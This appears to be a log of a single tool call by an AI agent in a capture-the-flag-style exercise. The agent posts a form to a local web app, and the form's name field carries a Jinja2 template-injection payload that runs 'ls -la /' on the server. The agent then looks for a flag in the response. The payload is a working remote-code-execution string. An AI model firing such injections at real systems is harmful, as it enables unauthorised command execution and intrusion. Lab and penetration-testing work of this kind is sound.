# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t@t.com","experience":"5","license":"DL1","name":"{{cycler.__init__.__globals__.os.popen('ls -la /').read()}}","phone":"1"},"keyword":"flag","method":"POST","regexp-match":"flag|FLAG","url":"http://127.0.0.1:32876/submit"},"identifier":"ssti_rce_ls_root"}
```

